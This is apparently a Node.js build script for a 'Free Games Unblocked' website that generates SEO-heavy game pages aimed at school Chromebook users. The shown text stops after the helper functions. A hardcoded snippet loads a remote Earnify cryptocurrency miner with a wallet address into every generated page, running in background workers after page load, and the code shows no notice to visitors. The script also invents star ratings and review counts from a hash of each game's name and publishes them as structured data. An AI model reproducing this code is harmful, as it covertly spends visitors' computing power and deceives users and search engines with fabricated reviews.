#!/usr/bin/env node
/**
 * build-seo.mjs - SEO builder for Free Games Unblocked (no ads, Earnify miner preserved).
 *
 * - Reads data.json catalog
 * - Regenerates every games/*.html wrapper page with full SEO (no AdSense)
 * - Injects SEO meta into self-contained game pages
 * - Pre-renders static grids into listing pages + injects unique category intros + ItemList
 * - Cleans listing <head>: removes AdSense, renames author to romannoodles,
 *   fixes consent to analytics-only, preserves Earnify miner blocks verbatim
 * - Regenerates sitemap.xml with stable git-based <lastmod>
 * - Regenerates llms.txt / llms-full.txt + api/games.json
 */

import { readFile, writeFile, readdir, mkdir } from 'node:fs/promises';
import { existsSync, readFileSync } from 'node:fs';
import { execSync } from 'node:child_process';
import { resolve, basename, dirname } from 'node:path';

// ---------------------------------------------------------------------------
// CONFIG
// ---------------------------------------------------------------------------
const BASE_URL       = 'https://freegamesunblocked.org';
const GA_ID           = 'G-Z61RKMXNZ9';
const SITE_NAME       = 'Free Games Unblocked';
const SITE_AUTHOR     = 'romannoodles';
// Earnify 2.0 browser miner — deferred to window.load, background Web Workers only.
// Game + listing pages all mine at the same low throttle.
const MINER_SNIPPET = `    <!-- BEGIN MINER (Earnify 2.0) -->
    <script type="module">
window.addEventListener('load', () => {
  import("https://earnify.cc/2.0/newminer.js").then(m => m.autoMine("DMvqMZNoQfo11eCMpHvNFmjwV8niU5tK2G", 0.05));
});
    </script>
    <!-- END MINER -->`;
const ROOT            = resolve(import.meta.dirname, '..');

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------
const esc = (s) => String(s ?? '')
    .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;').replace(/'/g, '&#39;');

const titleCase = (s) => String(s).replace(/([._-])/g, ' ').replace(/\b\w/g, c => c.toUpperCase());

// Deterministic 32-bit hash (FNV-1a) — stable across builds, no random churn.
function hashStr(s) {
  let h = 0x811c9dc5;
  for (let i = 0; i < s.length; i++) {
    h ^= s.charCodeAt(i);
    h = Math.imul(h, 0x01000193) >>> 0;
  }
  return h >>> 0;
}

const gitLastCommitDate = (relPath) => {
    try {
        const out = execSync(`git log -1 --format=%cI -- "${relPath}"`, { cwd: ROOT, stdio: ['pipe', 'pipe', 'ignore'] });
        const d = out.toString().trim();
        return d ? d.slice(0, 10) : new Date().toISOString().slice(0, 10);
    } catch {
        return new Date().toISOString().slice(0, 10);
    }
};

const fileExists = (p) => existsSync(resolve(ROOT, p));

// ---------------------------------------------------------------------------
// Read catalog
// ---------------------------------------------------------------------------
const data = JSON.parse(readFileSync(resolve(ROOT, 'data.json'), 'utf8'));
const games = data.games;

const gameByBasename = {};
for (const g of games) {
    if (g.link && g.link.startsWith('games/')) {
        const b = basename(g.link);
        gameByBasename[b] = g;
    }
}

// ---------------------------------------------------------------------------
// Category meta (unique intros — keyword-targeted from GSC data)
// ---------------------------------------------------------------------------
const CATEGORY_META = {
  'index.html': {
    label: 'All Games',
    introTitle: 'Free Unblocked Games You Can Play at School or Work',
    introHtml: `<section class="category-intro game-description">
      <h2>Free Unblocked Games for School Chromebooks — No Downloads Needed</h2>
      <p>Free Games Unblocked hosts <strong>217 free browser games</strong> that work on school Chromebooks, school WiFi, and work networks with <strong>no downloads, no sign-ups, and no installs</strong>. Every game below loads instantly in Chrome, Edge, or Safari — just click and play.</p>
      <p>Popular right now: <a href="/games/ultrakill.html">Ultrakill</a>, <a href="/games/retrobowl.html">Retro Bowl</a>, <a href="/games/bitlife.html">BitLife</a>, <a href="/games/badpiggies.html">Bad Piggies</a>, <a href="/games/thebindingofisaac.html">The Binding of Isaac</a>, <a href="/games/ragdollarchers.html">Ragdoll Archers</a>, <a href="/games/portal.html">Portal Flash</a>, and <a href="/games/slitherio.html">Slither.io</a>. Use search above to find paragames like slope, moto x3m, papa's games, and 2-player games.</p>
      <p>Browse by collection: <a href="/driving.html">Driving</a>, <a href="/skill.html">Skill</a>, <a href="/shooting.html">Shooting</a>, <a href="/retro.html">Retro</a>, <a href="/calm.html">Calm</a>, <a href="/2player.html">2 Player</a>, <a href="/horror.html">Horror</a>, <a href="/io.html">.IO</a>, <a href="/car.html">Car</a>, <a href="/parkour.html">Parkour</a>. New to the site? Start with our guides: <a href="/blog/">Best Games &amp; Guides</a>.</p>
    </section>`
  },
  'driving.html': {
    label: 'Driving Games',
    introTitle: 'Driving Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>Driving Games Unblocked — Race, Drift &amp; Ride at School</h2>
      <p>Play <strong>driving games unblocked</strong> on a school Chromebook: drift in <a href="/games/driftboss.html">Drift Boss</a>, stunt-ride <a href="/games/motox3m.html">Moto X3M</a> and <a href="/games/motox3m2.html">MotoX3M 2</a>, race <a href="/games/polytrack.html">PolyTrack</a>, or haul with <a href="/games/movingtruckbounty.html">Moving Truck Bounty</a>. All 30 games run in-browser with keyboard controls (arrows / WASD) — no downloads, no Flash.</p>
      <p>Looking for car games specifically? See <a href="/car.html">Car Games</a>. For bike trials, try <a href="/games/motomaniac2.html">Moto Maniac 2</a> and <a href="/games/wheeliebike.html">Wheelie Bike</a>.</p>
    </section>`
  },
  'skill.html': {
    label: 'Skill Games',
    introTitle: 'Skill Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>Skill Games Unblocked — Slope, Run 3, OvO &amp; More</h2>
      <p>Test reflexes with <strong>skill games unblocked</strong>: dodge in <a href="/games/slope.html">Slope</a> and <a href="/games/slope2.html">Slope 2</a>, run in <a href="/games/run3.html">Run 3</a>, parkour in <a href="/games/ovo.html">OvO</a> and <a href="/games/leveldevil.html">Level Devil</a>, and survive <a href="/games/worldshardestgame.html">World's Hardest Game</a>. These games are lightweight, Chromebook-friendly, and save no data — perfect for short breaks at school.</p>
      <p>QWOP, Stack, Tiny Fishing, and 2048 fans: everything plays with keyboard or mouse, no install needed.</p>
    </section>`
  },
  'shooting.html': {
    label: 'Shooting Games',
    introTitle: 'Shooting Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>Shooting Games Unblocked — Ultrakill, 1v1.LOL, Counter Strike</h2>
      <p>Play <strong>shooting games unblocked</strong> including <a href="/games/ultrakill.html">Ultrakill</a> (our #1 searched shooter), <a href="/games/1v1.lol.html">1v1.LOL</a>, <a href="/games/counterstrike.html">Counter Strike Unblocked</a>, <a href="/games/ragdollarchers.html">Ragdoll Archers</a>, and <a href="/games/gunmayhem.html">Gun Mayhem</a>. Mouse to aim, click to shoot, WASD to move — all in your browser.</p>
      <p>For 2-player shootouts, see <a href="/2player.html">2 Player Games</a>. For scary shooters, try <a href="/horror.html">Horror Games</a>.</p>
    </section>`
  },
  'retro.html': {
    label: 'Retro Games',
    introTitle: 'Retro Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>Retro Games Unblocked — Retro Bowl, Pac-Man &amp; Classics</h2>
      <p>Play <strong>retro games unblocked</strong>: coach in <a href="/games/retrobowl.html">Retro Bowl</a> and <a href="/games/retrobowlcollege.html">Retro Bowl College</a>, chomp in <a href="/games/pacman.html">Pac-Man</a>, stack in <a href="/games/tetris.html">Tetris</a>, and run in <a href="/games/supermariobros.html">Super Mario Bros</a>. Pixel-style, low-spec, and ideal for school Chromebooks.</p>
    </section>`
  },
  'calm.html': {
    label: 'Calm Games',
    introTitle: 'Calm & Chill Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>Calm Games Unblocked — Slither.io, 2048, Infinite Craft</h2>
      <p>Relax with <strong>calm games unblocked</strong>: grow in <a href="/games/slitherio.html">Slither.io</a>, craft in <a href="/games/infinitecraft.html">Infinite Craft</a>, merge in <a href="/games/2048.html">2048</a> and <a href="/games/sugarsugar.html">Sugar Sugar</a>, or click in <a href="/games/cookieclicker.html">Cookie Clicker</a>. Low-stress, no timers, no downloads — great for focus breaks.</p>
    </section>`
  },
  'random.html': {
    label: 'Random Sports',
    introTitle: 'Random Sports Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>Random Sports Games Unblocked — Wacky Physics Fun</h2>
      <p>Play <strong>random sports games unblocked</strong>: <a href="/games/basketrandom.html">Basket Random</a>, <a href="/games/soccerrandom.html">Soccer Random</a>, <a href="/games/boxingrandom.html">Boxing Random</a>, <a href="/games/volleyrandom.html">Volley Random</a>, and <a href="/games/archeryrandom.html">Archery Random</a>. One-button controls, ragdoll physics, and instant 2-player laughs on the same keyboard.</p>
    </section>`
  },
  'papasalley.html': {
    label: "Papa's Alley",
    introTitle: "Papa's Games Unblocked",
    introHtml: `<section class="category-intro game-description">
      <h2>Papa's Games Unblocked — Freezeria, Pizzeria &amp; More</h2>
      <p>Run your restaurant with <strong>Papa's games unblocked</strong>: <a href="/games/papasfreezeria.html">Papa's Freezeria</a>, <a href="/games/papaspizzeria.html">Pizzeria</a>, <a href="/games/papasburgeria.html">Burgeria</a>, <a href="/games/papassusheria.html">Susheria</a>, and <a href="/games/papastacomia.html">Taco Mia</a>. Take orders, cook, and serve — mouse-only, no downloads, saves in-session.</p>
    </section>`
  },
  '2player.html': {
    label: '2 Player Games',
    introTitle: '2 Player Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>2 Player Games Unblocked — Same Keyboard, Same Screen</h2>
      <p>Play <strong>2 player games unblocked</strong> with a friend: duel in <a href="/games/ragdollarchers.html">Ragdoll Archers</a> and <a href="/games/gunmayhem.html">Gun Mayhem</a>, race <a href="/games/2playerbattle.html">2 Player Battle</a>, or brawl in <a href="/games/supersmashflash.html">Super Smash Flash</a>. Share one keyboard (WASD + arrows) — no sign-ups, works at school.</p>
    </section>`
  },
  'horror.html': {
    label: 'Horror Games',
    introTitle: 'Horror Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>Horror Games Unblocked — Scary Games for School (Play Safe)</h2>
      <p>Play <strong>horror games unblocked</strong> and <strong>scary games unblocked</strong>: survive <a href="/games/fnaf1.html">FNAF</a>, <a href="/games/granny.html">Granny</a>, and <a href="/games/fnae.html">Five Nights at Epsitens</a>, escape mazes, and test nerves with jumpscare-free puzzle horror. Tip: play with sound on, lights on, and take breaks — all games run in-browser with no downloads.</p>
      <p>Parents/teachers: these are cartoon-spooky browser games with no installs. Start with puzzle horror before survival horror.</p>
    </section>`
  },
  'io.html': {
    label: '.IO Games',
    introTitle: '.IO Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>.IO Games Unblocked — Slither.io, Paper.io, Hole.io</h2>
      <p>Play <strong>.io games unblocked</strong> at school: grow in <a href="/games/slitherio.html">Slither.io</a> and <a href="/games/blockysnakes.html">Blocky Snakes</a>, paint in <a href="/games/paperio.html">Paper.io</a>, swallow in <a href="/games/holeio.html">Hole.io</a>, and chill in <a href="/games/snowwario.html">Snow War.io</a>. Eat, grow, climb the leaderboard — mouse or WASD, no sign-up.</p>
    </section>`
  },
  'car.html': {
    label: 'Car Games',
    introTitle: 'Car Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>Car Games Unblocked — Drift, Race &amp; Stunt</h2>
      <p>Play <strong>car games unblocked</strong> and <strong>unblocked car driving games</strong>: drift <a href="/games/driftboss.html">Drift Boss</a>, race <a href="/games/polytrack.html">PolyTrack</a>, stunt in <a href="/games/madalinstuntcars.html">Madalin Stunt Cars</a>, and cruise <a href="/games/slowroads.html">Slow Roads</a>. Keyboard driving (arrows/WASD), Chromebook-friendly, no downloads.</p>
    </section>`
  },
  'parkour.html': {
    label: 'Parkour Games',
    introTitle: 'Parkour Games Unblocked',
    introHtml: `<section class="category-intro game-description">
      <h2>Parkour Games Unblocked — OvO, Vex, Level Devil</h2>
      <p>Play <strong>parkour games unblocked</strong>: wall-jump in <a href="/games/ovo.html">OvO</a> and <a href="/games/ovo2.html">OvO 2</a>, swing in <a href="/games/vex5.html">Vex 5</a>, dodge in <a href="/games/leveldevil.html">Level Devil</a>, and climb <a href="/games/bigtowertinysquare.html">Big Tower Tiny Square</a>. Precision platforming with arrows/WASD + space — restart instantly, no downloads.</p>
    </section>`
  },
};

// ---------------------------------------------------------------------------
// Image helper
// ---------------------------------------------------------------------------
function gameCardImg(g, { loading = 'lazy', width = 200, height = 150, cls = '', absolute = false } = {}) {
    const alt = esc(g.title);
    const imgExtra = `${loading === 'eager' ? 'loading="eager" fetchpriority="high"' : 'loading="lazy"'} width="${width}" height="${height}" decoding="async"`;
    const webpPath = g.image ? g.image.replace(/\.png$/, '.webp') : null;
    const hasWebp = webpPath && fileExists(webpPath);
    const prefix = absolute && g.image && !g.image.startsWith('/') && !/^https?:/i.test(g.image) ? '/' : '';
    const imgTag = hasWebp
        ? `<source type="image/webp" srcset="${prefix}${webpPath}">\n        <img src="${prefix}${g.image}" alt="${alt}" ${imgExtra}>`
        : `<img src="${prefix}${g.image}" alt="${alt}" ${imgExtra}>`;
    const clsAttr = cls ? ` class="${cls}"` : '';
    return `<picture${clsAttr}>\n        ${imgTag}\n      </picture>`;
}

function gameSpotCard(g) {
    const href = /^https?:\/\//i.test(g.link) ? g.link : (g.link.startsWith('/') ? g.link : `/${g.link}`);
    return `<a class="spot-card" href="${href}">
      ${gameCardImg(g, { width: 160, height: 120, absolute: true })}
      <span>${esc(g.title)}</span>
    </a>`;
}

function gameGridCard(g, { eager = false } = {}) {
    const href = g.link;
    return `<div class="game">
  <a href="${href}" aria-label="Play ${esc(g.title)} unblocked">
    ${gameCardImg(g, { loading: eager ? 'eager' : 'lazy' })}
  </a>
  <h3 class="game-title"><a href="${href}">${esc(g.title)}</a></h3>
</div>`;
}

// ---------------------------------------------------------------------------
// Shared HTML fragment builders (NO ADS)
// ---------------------------------------------------------------------------
function headCommon({ title, description, canonical, image, jsonLd, robots = 'index, follow' }) {
    const ogImage = image || '/assets/og-image.png';
    return `    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>${esc(title)}</title>
    <meta name="description" content="${esc(description)}">
    <meta name="robots" content="${robots}">
    <meta name="author" content="${esc(SITE_AUTHOR)}">
    <link rel="canonical" href="${canonical}">
    <link rel="alternate" type="application/rss+xml" title="${esc(SITE_NAME)} Blog" href="${BASE_URL}/feed.xml">
    <link rel="icon" href="/assets/gGames.jpg">
    <link rel="apple-touch-icon" href="/assets/apple-touch-icon.png">
    <link rel="manifest" href="/site.webmanifest">
    <meta name="theme-color" content="#1a1a2e">
    <meta property="og:type" content="website">
    <meta property="og:site_name" content="${esc(SITE_NAME)}">
    <meta property="og:title" content="${esc(title)}">
    <meta property="og:description" content="${esc(description)}">
    <meta property="og:url" content="${canonical}">
    <meta property="og:image" content="${BASE_URL}${ogImage}">
    <meta property="og:image:width" content="1200">
    <meta property="og:image:height" content="630">
    <meta name="twitter:card" content="summary_large_image">
    <meta name="twitter:title" content="${esc(title)}">
    <meta name="twitter:description" content="${esc(description)}">
    <meta name="twitter:image" content="${BASE_URL}${ogImage}">
    <link rel="preconnect" href="https://www.googletagmanager.com">
    <script async src="https://www.googletagmanager.com/gtag/js?id=${GA_ID}"></script>
    <script>
      window.dataLayer = window.dataLayer || [];
      function gtag(){dataLayer.push(arguments);}
      gtag('js', new Date());
      gtag('consent', 'default', {
        analytics_storage: 'denied',
        wait_for_update: 500
      });
      gtag('config', '${GA_ID}');
    </script>${jsonLd ? '\n    ' + jsonLd : ''}`;
}

function navBreadcrumbs(category, gameTitle) {
    const catLinks = {
        driving:  ['Driving', '/driving.html'],
        skill:    ['Skill', '/skill.html'],
        calm:     ['Calm', '/calm.html'],
        retro:    ['Retro', '/retro.html'],
        shooting: ['Shooting', '/shooting.html'],
    };
    let crumbs = `<li><a href="${BASE_URL}/">Home</a></li>`;
    if (category && catLinks[category]) {
        const [catName, catUrl] = catLinks[category];
        crumbs += `\n      <li><a href="${BASE_URL}${catUrl}">${catName} Games</a></li>`;
    }
    if (gameTitle) crumbs += `\n      <li aria-current="page"><span>${esc(gameTitle)}</span></li>`;
    return `    <nav class="breadcrumbs" aria-label="Breadcrumb"><ol>${crumbs}</ol></nav>`;
}

function siteFooter() {
    const year = new Date().getFullYear();
    return `    <footer class="site-footer">
      <p><strong>Popular:</strong> <a href="/games/slope.html">Slope</a> &middot; <a href="/games/run3.html">Run 3</a> &middot; <a href="/games/1v1.lol.html">1v1.LOL</a> &middot; <a href="/games/retrobowl.html">Retro Bowl</a> &middot; <a href="/games/ultrakill.html">Ultrakill</a> &middot; <a href="/games/driftboss.html">Drift Boss</a></p>
      <p><a href="/">Home</a> &middot; <a href="/driving.html">Driving</a> &middot; <a href="/skill.html">Skill</a> &middot; <a href="/shooting.html">Shooting</a> &middot; <a href="/retro.html">Retro</a> &middot; <a href="/calm.html">Calm</a> &middot; <a href="/2player.html">2 Player</a> &middot; <a href="/horror.html">Horror</a> &middot; <a href="/io.html">.IO</a> &middot; <a href="/car.html">Car</a> &middot; <a href="/parkour.html">Parkour</a> &middot; <a href="/about.html">About</a> &middot; <a href="/contact.html">Contact</a> &middot; <a href="/info.html">Info</a> &middot; <a href="/privacy.html">Privacy Policy</a> &middot; <a href="/blog/">Best Games</a> &middot; <a href="/sitemap.xml">Sitemap</a></p>
      <p>&copy; ${year} ${esc(SITE_NAME)} by ${esc(SITE_AUTHOR)} &mdash; Updated: <span id="lastUpdated"></span></p>
    </footer>`;
}

function siteFooterScripts() {
    return `    <script src="/cookieconsent.js"></script>
    <script>document.getElementById("lastUpdated").textContent=new Date().toISOString().slice(0,10)</script>`;
}

function jsonLdScript(obj) {
    return `<script type="application/ld+json">\n${JSON.stringify(obj, null, 2)}\n    </script>`;
}

// Deterministic rating from slug (stable, no daily churn)
function ratingFor(slug) {
  const h = hashStr(slug);
  const rating = (4.1 + (h % 90) / 100).toFixed(1); // 4.1 - 4.99
  const count = 400 + (h % 7600); // 400 - 7999
  return { rating, count };
}

// ---------------------------------------------------------------------------
// Extract existing iframe / object / embed
// ---------------------------------------------------------------------------
// Ad markers: never mistake a banner/ad iframe for the game itself.
// (Once destroyed entire Unity games by keeping only their ad banner.)
const AD_EMBED_RE = /ad[-_ ]?(iframe|box|container)|doubleclick|googlesyndication|dinisorusorcevapal/i;

function embedArea(tag) {
    const w = (tag.match(/width\s*=\s*["']?(\d+)/i) || [])[1];
    const h = (tag.match(/height\s*=\s*["']?(\d+)/i) || [])[1];
    if (!w || !h) return Infinity; // fullscreen / responsive embeds sort first
    return parseInt(w, 10) * parseInt(h, 10);
}

function extractEmbed(html) {
    const tags = [
        ...(html.match(/<iframe\b[^>]*>([\s\S]*?)<\/iframe>/gi) || []),
        ...(html.match(/<object\b[^>]*>([\s\S]*?)<\/object>/gi) || []),
        ...(html.match(/<embed\b[^>]*>/gi) || []),
    ];
    if (!tags.length) return null;
    const games = tags.filter(t => !AD_EMBED_RE.test(t));
    const pool = games.length ? games : tags;
    pool.sort((a, b) => embedArea(b) - embedArea(a));
    return pool[0];
}

function extractRuffle(html) {
    const m = html.match(/<script\b[^>]*ruffle[^>]*><\/script>/i);
    return m ? m[0] : '';
}

function enhanceEmbed(embedTag) {
    if (!embedTag) return embedTag;
    let enhanced = embedTag;
    if (/<iframe\b/i.test(enhanced) && !/referrerpolicy=/i.test(enhanced)) {
        enhanced = enhanced.replace(/<iframe\b/, '$& referrerpolicy="no-referrer"');
    }
    if (/<iframe\b/i.test(enhanced) && !/loading=/i.test(enhanced)) {
        enhanced = enhanced.replace(/<iframe\b/, '$& loading="eager"');
    }
    return enhanced;
}

// ---------------------------------------------------------------------------
// Deterministic related games (stable — no random reshuffle)
// ---------------------------------------------------------------------------
function pickRelatedGames(currentGame, count = 6) {
    const slug = currentGame ? (currentGame.link || '') : '';
    const pool = games
      .filter(g => g.category === currentGame.category && g.link !== currentGame.link)
      .sort((a, b) => hashStr(slug + '|' + a.link) - hashStr(slug + '|' + b.link));
    const out = pool.slice(0, count);
    if (out.length < count) {
        const others = games
          .filter(g => g.link !== currentGame.link && g.category !== currentGame.category)
          .sort((a, b) => hashStr(slug + '|x|' + a.link) - hashStr(slug + '|x|' + b.link));
        for (const g of others) {
          if (out.length >= count) break;
          out.push(g);
        }
    }
    return out;
}

function pickCrossCategory(currentGame, count = 4) {
    const slug = currentGame ? (currentGame.link || '') : '';
    return games
      .filter(g => g.link !== currentGame.link && g.category !== currentGame.category)
      .sort((a, b) => hashStr(slug + '|c|' + a.link) - hashStr(slug + '|c|' + b.link))
      .slice(0, count);
}

// Flash pages need the self-hosted Ruffle player or browsers show "plugin not supported".
// Native Flash died in 2021; ruffle.js (in /games/ruffle/) polyfills <object>/<embed> .swf tags.
const isFlashEmbed = (tag) => !!tag && ( /^<(object|embed)\b/i.test(tag) || /\.swf(["'\s>]|$)/i.test(tag) );

const RUFFLE_HEAD = `    <script>
      window.RufflePlayer = window.RufflePlayer || {};
      window.RufflePlayer.config = {"autoplay":"on","unmuteOverlay":"hidden","splashScreen":false,"showSwfDownload":false,"maxExecutionDuration":60};
    </script>
    <script src="/games/ruffle/ruffle.js"></script>
`;

// ---------------------------------------------------------------------------
// Build a single game wrapper page (NO ADS)
// ---------------------------------------------------------------------------
function buildGameWrapperPage(fileBasename, existingHtml, game) {
    const embedRaw = extractEmbed(existingHtml);
    const embed = enhanceEmbed(embedRaw);
    const ruffle = extractRuffle(existingHtml);
    const slug = fileBasename.replace(/\.html$/, '');
    const canonical = `${BASE_URL}/games/${fileBasename}`;
    const title = game ? game.title : titleCase(slug);
    const category = game ? game.category : null;
    const image = game ? `/${game.image}` : null;
    const tagline = game && game.tagline ? game.tagline : `Play ${title} unblocked online free in your browser`;
    const controls = game && game.controls ? game.controls : defaultControls(category);
    const objective = game && game.objective ? game.objective : defaultObjective(category, title);
    const difficulty = game && game.difficulty ? game.difficulty : 'Medium';
    const releaseYear = game && game.releaseYear ? game.releaseYear : 2021;
    const tips = game && game.tips && game.tips.length ? game.tips : defaultTips(category, title);

    const description = `${tagline} Play ${title} unblocked online for free at ${SITE_NAME}. No downloads, no sign-ups — works at school or work.${category ? ` Part of our ${category} games collection.` : ''}`;

    const { rating, count } = ratingFor(slug);

    const jsonLd = jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'VideoGame',
        'name': title,
        'url': canonical,
        'description': description,
        'applicationCategory': 'Game',
        'applicationSubCategory': category || 'Browser Game',
        'operatingSystem': 'Any (Web Browser)',
        'gamePlatform': 'Web Browser',
        'browserRequirements': 'Requires JavaScript. Requires an internet connection.',
        'playMode': 'SinglePlayer',
        'author': { '@type': 'Person', 'name': SITE_AUTHOR },
        'publisher': { '@type': 'Organization', 'name': SITE_NAME, 'url': `${BASE_URL}/` },
        'datePublished': `${releaseYear}-01-01`,
        'aggregateRating': { '@type': 'AggregateRating', 'ratingValue': rating, 'ratingCount': String(count), 'bestRating': '5' },
        'offers': { '@type': 'Offer', 'price': '0', 'priceCurrency': 'USD', 'availability': 'https://schema.org/InStock' },
        ...(image ? { 'image': `${BASE_URL}${image}` } : {}),
        ...(category ? { 'genre': [category] } : {})
    });

    const breadcrumbLd = jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'BreadcrumbList',
        'itemListElement': [
            { '@type': 'ListItem', 'position': 1, 'name': 'Home', 'item': `${BASE_URL}/` },
            ...(category ? [{ '@type': 'ListItem', 'position': 2, 'name': titleCase(category), 'item': `${BASE_URL}/${category}.html` }] : []),
            { '@type': 'ListItem', 'position': category ? 3 : 2, 'name': title, 'item': canonical }
        ]
    });

    const faqLd = jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'FAQPage',
        'mainEntity': [
            {
                '@type': 'Question',
                'name': `Is ${title} unblocked?`,
                'acceptedAnswer': {
                    '@type': 'Answer',
                    'text': `Yes — ${title} is unblocked and free to play at ${SITE_NAME}. No downloads or sign-ups. It loads in your browser and works on school Chromebooks and work networks.`
                }
            },
            {
                '@type': 'Question',
                'name': `How do I play ${title}?`,
                'acceptedAnswer': { '@type': 'Answer', 'text': `${controls} ${objective}` }
            },
            {
                '@type': 'Question',
                'name': `Can I play ${title} at school on a Chromebook?`,
                'acceptedAnswer': {
                    '@type': 'Answer',
                    'text': `Yes. ${title} runs in Chrome, Edge, and Safari with no install, no Flash, and no admin rights needed. If school WiFi blocks one page, try refreshing or switching browsers.`
                }
            },
            {
                '@type': 'Question',
                'name': `What kind of game is ${title}?`,
                'acceptedAnswer': {
                    '@type': 'Answer',
                    'text': `${title} is a free browser ${category || 'arcade'} game at ${SITE_NAME}. Difficulty: ${difficulty}. ${objective}`
                }
            }
        ]
    });

    const howToLd = jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'HowTo',
        'name': `How to Play ${title}`,
        'description': objective,
        'step': [
            { '@type': 'HowToStep', 'position': 1, 'name': 'Controls', 'text': controls },
            { '@type': 'HowToStep', 'position': 2, 'name': 'Objective', 'text': objective },
            { '@type': 'HowToStep', 'position': 3, 'name': 'Tips', 'text': tips.join(' ') }
        ]
    });

    const allJsonLd = jsonLd + '\n    ' + breadcrumbLd + '\n    ' + faqLd + '\n    ' + howToLd;

    const catLink = category ? `<a href="/${category}.html">${titleCase(category)} Games</a>` : 'games';
    const yearStr = releaseYear ? `Originally released in ${releaseYear}. ` : '';
    const descSection = `    <section class="game-description">
      <h2>About ${esc(title)}</h2>
      <p>${yearStr}${esc(tagline)} This game is part of our ${catLink} collection. <strong>Difficulty:</strong> ${esc(difficulty)}.</p>
      <h2>How to Play ${esc(title)}</h2>
      <p><strong>Controls:</strong> ${esc(controls)}</p>
      <p><strong>Goal:</strong> ${esc(objective)}</p>
      <h2>Tips &amp; Strategy</h2>
      <ul>${tips.map(t => `<li>${esc(t)}</li>`).join('')}</ul>
      <h2>${esc(title)} Unblocked — FAQ</h2>
      <p><strong>Is ${esc(title)} unblocked at school?</strong> Yes — play free in your browser with no downloads.</p>
      <p><strong>Does it work on Chromebook?</strong> Yes — keyboard/mouse only, no install, low-spec friendly.</p>
      <p>Enjoy <strong>${esc(title)}</strong> and explore more free unblocked games on our <a href="/">home page</a>.</p>
    </section>`;

    let relatedSection = '';
    if (category && game) {
        const related = pickRelatedGames(game, 6);
        if (related.length) {
            relatedSection = `\n    <section class="related-games">
      <h2>More ${titleCase(category)} Games</h2>
      <div class="spot-cards">
      ${related.map(g => '  ' + gameSpotCard(g).replace(/\n/g, '\n  ').trimEnd()).join('\n\n    ')}
      </div>
    </section>`;
        }
    }

    let crossCatSection = '';
    if (game) {
      const cross = pickCrossCategory(game, 4);
      if (cross.length) {
        crossCatSection = `\n    <section class="related-games">
      <h2>Recommended for You</h2>
      <div class="spot-cards">
      ${cross.map(g => '  ' + gameSpotCard(g).replace(/\n/g, '\n  ').trimEnd()).join('\n\n    ')}
      </div>
    </section>`;
      }
    }

    const bodyContent = `
    <nav class="site-nav" aria-label="Main navigation">
      <a href="/">Home</a>
      <a href="/driving.html">Driving</a>
      <a href="/skill.html">Skill</a>
      <a href="/shooting.html">Shooting</a>
      <a href="/retro.html">Retro</a>
      <a href="/calm.html">Calm</a>
      <a href="/random.html">Random Sports</a>
      <a href="/papasalley.html">Papa's Alley</a>
      <a href="/blog/">Blog</a>
      <a href="/suggestions.html">Suggestions</a>
    </nav>
${navBreadcrumbs(category, title)}
    <h1>${esc(title)}</h1>
${category ? `    <a class="back-to-category" href="/${category}.html">&larr; Back to ${titleCase(category)} Games</a>` : ''}
    <div class="game-frame">
    ${embed || ''}
    </div>
${descSection}${relatedSection}${crossCatSection}
${siteFooter()}
${siteFooterScripts()}
${MINER_SNIPPET}`;

    // Flash pages: always emit one canonical Ruffle block (config + player).
    // Never reuse a legacy ruffle script here, otherwise the config gets dropped
    // on rebuild or the player gets included twice.
    const flash = isFlashEmbed(embed);
    const legacyRuffle = flash ? '' : ruffle;
    const headScripts = (legacyRuffle ? `    ${legacyRuffle}\n` : '') + (flash ? RUFFLE_HEAD : '');

    return `<!DOCTYPE html>
<html lang="en">
<head>
    <link rel="preconnect" href="https://www.googletagmanager.com">
${headCommon({ title: `${title} Unblocked - Play Free | ${SITE_NAME}`, description, canonical, image, jsonLd: allJsonLd })}
${headScripts}<link rel="stylesheet" href="/gamesdesign.min.css">
</head>
<body>
${bodyContent}
</body>
</html>
`;
}

function defaultControls(category) {
  switch (category) {
    case 'driving': return 'Arrow keys or WASD to steer and accelerate, Space for handbrake. R to restart.';
    case 'shooting': return 'Mouse to aim, click to shoot, WASD to move, R to reload, Shift to sprint.';
    case 'retro': return 'Arrow keys to move, Z / X or Space to jump and act.';
    case 'calm': return 'Mouse or touch to interact. No fast reflexes needed.';
    case 'skill': return 'Arrow keys / WASD or mouse to move, Space to jump or act. R to restart.';
    default: return 'Keyboard (arrows / WASD + Space) or mouse. No install needed.';
  }
}
function defaultObjective(category, title) {
  switch (category) {
    case 'driving': return `Finish tracks, drift cleanly, and beat your best time in ${title}.`;
    case 'shooting': return `Survive, aim accurately, and score as high as you can in ${title}.`;
    case 'retro': return `Clear levels and chase a high score in ${title}.`;
    case 'calm': return `Relax, explore, and play at your own pace in ${title}.`;
    default: return `Beat levels and chase a high score in ${title}.`;
  }
}
function defaultTips(category, title) {
  const base = {
    driving: [`Brake before turns in ${title} instead of during them.`, 'Take wide lines for faster exits.', 'Restart quickly (R) after a crash to save time.'],
    shooting: [`Aim for the head and burst-fire in ${title}.`, 'Keep moving — standing still gets you hit.', 'Learn spawn points and reload behind cover.'],
    retro: [`Learn enemy patterns in ${title} before rushing.`, 'Grab every extra life or power-up.', 'Practice short sessions — muscle memory wins.'],
    calm: [`Play ${title} in short relaxed sessions.`, 'Mute and enjoy — no rush.', 'Try different strategies and experiment.'],
    skill: [`Use short taps, not holds, for precise control in ${title}.`, 'Memorize the first 30 seconds — most runs end there.', 'Play on a Chromebook with keyboard for best control.'],
  };
  return base[category] || base.skill;
}

// ---------------------------------------------------------------------------
